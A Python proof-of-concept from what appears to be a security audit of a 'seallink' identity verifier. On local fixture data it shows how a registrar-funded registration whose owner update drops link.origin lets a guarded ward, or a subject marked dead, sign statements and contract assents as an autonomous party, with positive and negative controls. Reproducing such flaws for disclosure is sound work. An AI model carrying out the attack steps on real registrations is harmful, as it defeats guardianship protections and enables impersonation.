#!/usr/bin/env python3
"""
PoC ORIG-01 (HIGH) — A confirmed `0x0c`-bound WARD (and an ENDED subject) acts autonomously:
history-based origin detection ignores the mandatory `link.origin` of a registrar-funded
`OP_NAME_FIRSTUPDATE`, and the only other detector (`ChainView.registered_bindings`) cannot be
derived from chain data and is never populated by the reference cold adapter.

Normative text
  * SPEC-04 §2.2 item 3 (spec/SPEC-04-origin-and-guardianship.md:60): "For EVERY `0x0c`-bound
    registration ... `OP_NAME_FIRSTUPDATE` (`updates[0]`) MUST commit `{"link":{"origin":...}}`
    ... so cold observers inspecting `name_history` immediately discover ward status from block 0
    of the registration without any blind window." ... "Once a `link.origin` pin is established on
    a self-funded `FIRSTUPDATE`, an owner-authored `OP_NAME_UPDATE`, or a confirmed `0x0c` binding,
    removing or altering `link.origin` in a later update NEVER unbinds an already confirmed
    registration and MUST NOT allow a ward to bypass guardianship (`WARD_AUTONOMOUS_FORBIDDEN` /
    `ORIGIN_UNVERIFIED`)."
  * SPEC-04 §3.3 `SL-ORIG-006` (line 97-99): ward `identity-link` statement / assent with top-level
    `signatures` -> `WARD_AUTONOMOUS_FORBIDDEN`.
  * SPEC-05 §2.1 (spec/SPEC-05-contracts-and-credentials.md:27): autonomous `name_pin` party MUST be
    refused `WARD_AUTONOMOUS_FORBIDDEN` "if that registration belongs to a non-emancipated ward".
  * SPEC-04 §5.1 `SL-ORIG-012` (line 189): `seallink-end/1` "refuses all future admission
    (`SUBJECT_ENDED`)".
  * vectors/RUNNERS.md §3.2 (line 89): `verify_statement` (no `guardian_approvals`) -> `forbid_ward`.

Verifier
  * tools/seallink_verifier.py `resolve_name` l.2209-2218: `link.origin` on `updates[0]` is skipped
    unless `firstupdate_self_funded` is true; only owner-authored later updates count.
  * `_verify_rebound_pin` l.2534-2536 / `verify_assent` l.5820-5825 / `admit_and_reserve` l.9368-9372:
    the only fallback is `chain.raw["registered_bindings"]`.
  * `verify_origin_and_status` l.4013-4015 accepts the binding as soon as `updates[0]` commits
    `link.origin` (self-funded or not) -> the registration IS a confirmed ward binding.
  * A `0x0c` frame commits only `id(seallink-name-binding/1)` (registry/opreturn-actions.json 0x0c),
    so the registration outpoint cannot be recovered from chain data; `tools/nc_rpc_adapter.py`
    (the reference cold observer, CONFORMANCE.md §3 item 1) never emits `registered_bindings`.

Attack (the holders of the ward name's `owner_policy` threshold — e.g. former guardians after
majority / roster removal / subject end, or the operator of an agent ward; only their own name keys)
  1. Register the ward name with a NAME_NEW funded from a different script (the usual
     registrar-funded flow) -> `firstupdate_self_funded` is false. `updates[0]` carries
     `link.origin` as the binding ceremony demands; the registrar confirms the `0x0c` binding.
  2. Never write `link.origin` in an owner-authored update: publish `{"link":{"grant":K}}` only.
  3. Sign ward actions with K as an ordinary autonomous name. Present no origin bundle (or even
     present it — it is not consulted).

Controls
  * POSITIVE: on the attack chain `verify_origin_and_status` returns capacity "ward" for the very
    same registration (the `0x0c` binding is valid and confirmed).
  * NEGATIVE 1: identical keys/objects, but the owner update keeps `link.origin`
    -> `ORIGIN_UNVERIFIED` (no bundle) / `WARD_AUTONOMOUS_FORBIDDEN` (bundle).
  * NEGATIVE 2: attack chain + a pre-seeded `registered_bindings` entry -> same refusals.

Exit status: 0 iff the bypass reproduces (attacks ADMIT while all controls refuse).
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

sys.dont_write_bytecode = True
ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

G = rm.GENESIS_MAIN
FX = rm._base_origin_fixture()
OB = FX["origin_bundle"]
NB = OB["name_binding"]
OID = FX["_origin_id"]
WARD_K = FX["_keys"]["ward_gr"]  # key the name owners publish as link.grant of the ward name
WARD_PIN = {"name": NB["name"], "owner_policy": NB["owner_policy"], "registration": NB["registration"]}
REG_KEY = f"{NB['registration']['txid']}:{NB['registration']['vout']}"
NOW = FX["chain"]["now"]


def verifier() -> sv.Tier1Verifier:
    return sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=G,
        trusted_origin_issuer_pins=FX["trusted_origin_issuer_pins"],
        enforce_schemas=True,
        require_jsonschema=True,
    )


def ward_history(owner_update_value: dict[str, Any]) -> dict[str, Any]:
    """updates[0]: registrar-funded FIRSTUPDATE committing link.origin (as the 0x0c ceremony requires);
    updates[1]: owner-authored SIGHASH_ALL NAME_UPDATE with `owner_update_value`."""
    first = sv.make_name_history(
        NB["name"], NB["registration"], NB["owner_policy"], {"link": {"origin": OID}},
        first_height=749005, first_only=True, firstupdate_self_funded=False,
    )
    second = sv.make_name_history(
        NB["name"], NB["registration"], NB["owner_policy"], owner_update_value,
        first_height=749005, update_height=749015,
    )
    first["updates"].append(second["updates"][1])
    return first


def chain_with(owner_update_value: dict[str, Any], *, registered: bool = False, base: dict[str, Any] | None = None) -> dict[str, Any]:
    ch = copy.deepcopy(base if base is not None else FX["chain"])
    ch["names"][NB["name"]] = ward_history(owner_update_value)
    if registered:
        ch["registered_bindings"] = {REG_KEY: OID}
    return ch


HONEST_VALUE = {"link": {"grant": WARD_K["xonly"], "origin": OID}}  # owner update preserves link.origin
STRIPPED_VALUE = {"link": {"grant": WARD_K["xonly"]}}  # owner never writes link.origin

# --- ward acting autonomously #1: identity-link statement signed with the name's link.grant key
PEER = {
    "name": "id/civil-registry",
    "owner_policy": FX["trusted_origin_issuer_pins"][0]["owner_policy"],
    "registration": FX["trusted_origin_issuer_pins"][0]["registration"],
}
STMT = sl.sign_envelope(
    {
        "genesis": G, "issuer": WARD_PIN, "network": "main", "not_after": NOW + 600, "not_before": NOW, "seq": 1,
        "statement_kind": "identity-link",
        "subject": {"peer": PEER, "relation": "member-of", "roles": ["student"]},
        "type": "seallink-statement/1",
    },
    [WARD_K["sk"]],
)

# --- ward acting autonomously #2: listed as an ordinary autonomous party of a contract (SPEC-05 §2.1)
CONTRACT = copy.deepcopy(FX["contract"])
CONTRACT["parties"][0] = {
    "name_pin": WARD_PIN, "party_id": "student-1", "role": "student_ward",
    "signing_policy": {"m": 1, "pks": [WARD_K["xonly"]]},
}
ASSENT = sl.sign_envelope(
    {
        "expires_at": NOW + 3600, "genesis": G, "issued_at": NOW - 10, "network": "main",
        "nonce": rm._h32("orig01-assent-nonce"), "party_id": "student-1", "party_name": NB["name"],
        "party_role": "student_ward", "target_id": sl.object_id(CONTRACT),
        "target_type": "seallink-contract/1", "type": "seallink-assent/1",
    },
    [WARD_K["sk"]],
)


def origin_status(chain: dict[str, Any], bundle: dict[str, Any]) -> str:
    st, err = verifier().verify_origin_and_status(bundle, sv.ChainView(chain))
    return err or f"capacity={st['capacity']}"


def stmt(chain: dict[str, Any], bundle: dict[str, Any] | None) -> str:
    r = verifier().verify_statement(STMT, sv.ChainView(chain), origin_bundle=bundle)
    return r.refusal_code or r.verdict


def assent(chain: dict[str, Any], bundle: dict[str, Any] | None) -> str:
    r = verifier().verify_assent(ASSENT, CONTRACT, bundle, sv.ChainView(chain))
    return r.refusal_code or r.verdict


def ended_fixture() -> tuple[dict[str, Any], dict[str, Any]]:
    """Same ward, but the end authority confirmed seallink-end/1 (subject died) at height 750050."""
    op = OB["origin"]["payload"]
    ep = {
        "basis_sha256": rm._h32("orig01-end-basis"), "genesis": G, "issued_at": NOW - 100, "issuer": op["issuer"],
        "network": "main", "origin_id": OID, "reason": "death",
        "status_prev_outpoint": {"txid": op["status_seal"]["txid"], "vout": op["status_seal"]["vout"]},
        "type": "seallink-end/1",
    }
    end_env = sl.sign_envelope(ep, [FX["_keys"]["reg_cred"]["sk"]])
    etx = rm._h32("orig01-end-tx")
    ch = copy.deepcopy(FX["chain"])
    ch["txs"][op["status_seal"]["txid"]]["outputs"]["0"]["spent_by_txid"] = etx
    ch["txs"][etx] = {
        "confirmed_height": 750050,
        "inputs": [sv.make_segwit_input(op["status_seal"]["txid"], op["status_seal"]["vout"])],
        "opreturn_hex": sl.encode_opreturn(0x09, sl.content_addr(end_env)).hex(),
        "outputs": {},
    }
    bundle = copy.deepcopy(OB)
    bundle["end_record"] = end_env
    return ch, bundle


def main() -> int:
    ok = True

    def expect(label: str, got: str, want: set[str], spec: str) -> None:
        nonlocal ok
        good = got in want
        ok = ok and good
        print(f"  [{'ok ' if good else 'BAD'}] {label:66s} observed={got:28s} spec-expected={spec}")

    adapter_src = (ROOT / "tools" / "nc_rpc_adapter.py").read_text(encoding="utf-8")
    print(f"reference cold adapter mentions `registered_bindings`: {'registered_bindings' in adapter_src}")

    honest = chain_with(HONEST_VALUE)
    attack = chain_with(STRIPPED_VALUE)
    seeded = chain_with(STRIPPED_VALUE, registered=True)

    print("\nPOSITIVE CONTROL — the attack chain carries a valid confirmed 0x0c ward binding")
    expect("verify_origin_and_status(attack chain, bundle)", origin_status(attack, OB), {"capacity=ward"}, "capacity=ward")

    print("\nNEGATIVE CONTROL 1 — owner-authored update preserves link.origin (history detection works)")
    expect("statement, no bundle", stmt(honest, None), {"ORIGIN_UNVERIFIED"}, "ORIGIN_UNVERIFIED")
    expect("statement, bundle", stmt(honest, OB), {"WARD_AUTONOMOUS_FORBIDDEN"}, "WARD_AUTONOMOUS_FORBIDDEN")
    expect("assent as autonomous party, no bundle", assent(honest, None), {"ORIGIN_UNVERIFIED"}, "ORIGIN_UNVERIFIED")
    expect("assent as autonomous party, bundle", assent(honest, OB), {"WARD_AUTONOMOUS_FORBIDDEN"}, "WARD_AUTONOMOUS_FORBIDDEN")

    print("\nNEGATIVE CONTROL 2 — attack chain + pre-seeded verifier-local registered_bindings index")
    expect("statement, no bundle", stmt(seeded, None), {"ORIGIN_UNVERIFIED"}, "ORIGIN_UNVERIFIED")
    expect("statement, bundle", stmt(seeded, OB), {"WARD_AUTONOMOUS_FORBIDDEN"}, "WARD_AUTONOMOUS_FORBIDDEN")
    expect("assent as autonomous party, bundle", assent(seeded, OB), {"WARD_AUTONOMOUS_FORBIDDEN"}, "WARD_AUTONOMOUS_FORBIDDEN")

    print("\nATTACK — registrar-funded FIRSTUPDATE link.origin + owner update without link.origin, cold ChainView")
    a1 = stmt(attack, None)
    a2 = stmt(attack, OB)
    a3 = assent(attack, None)
    a4 = assent(attack, OB)
    for lbl, got in (
        ("ward identity-link statement, no bundle", a1),
        ("ward identity-link statement, bundle PROVING ward status supplied", a2),
        ("ward assent as autonomous contract party, no bundle", a3),
        ("ward assent as autonomous contract party, bundle supplied", a4),
    ):
        print(f"  [{'VULN' if got == 'ADMIT' else 'safe'}] {lbl:66s} observed={got:28s} spec-expected=WARD_AUTONOMOUS_FORBIDDEN / ORIGIN_UNVERIFIED")

    print("\nATTACK (subject ended) — seallink-end/1 confirmed; name owners keep signing as the dead subject")
    end_chain, end_bundle = ended_fixture()
    expect("control: verify_origin_and_status(end bundle)", origin_status(chain_with(STRIPPED_VALUE, base=end_chain), end_bundle), {"SUBJECT_ENDED"}, "SUBJECT_ENDED")
    expect("control: statement, honest history, end bundle", stmt(chain_with(HONEST_VALUE, base=end_chain), end_bundle), {"SUBJECT_ENDED"}, "SUBJECT_ENDED")
    a5 = stmt(chain_with(STRIPPED_VALUE, base=end_chain), end_bundle)
    print(f"  [{'VULN' if a5 == 'ADMIT' else 'safe'}] {'statement, stripped history, end bundle supplied':66s} observed={a5:28s} spec-expected=SUBJECT_ENDED")

    vuln = ok and all(x == "ADMIT" for x in (a1, a2, a3, a4, a5))
    print("\nRESULT:", "VULNERABLE — ward / ended subject admitted as an autonomous actor" if vuln else "not reproduced")
    return 0 if vuln else 1


if __name__ == "__main__":
    sys.exit(main())
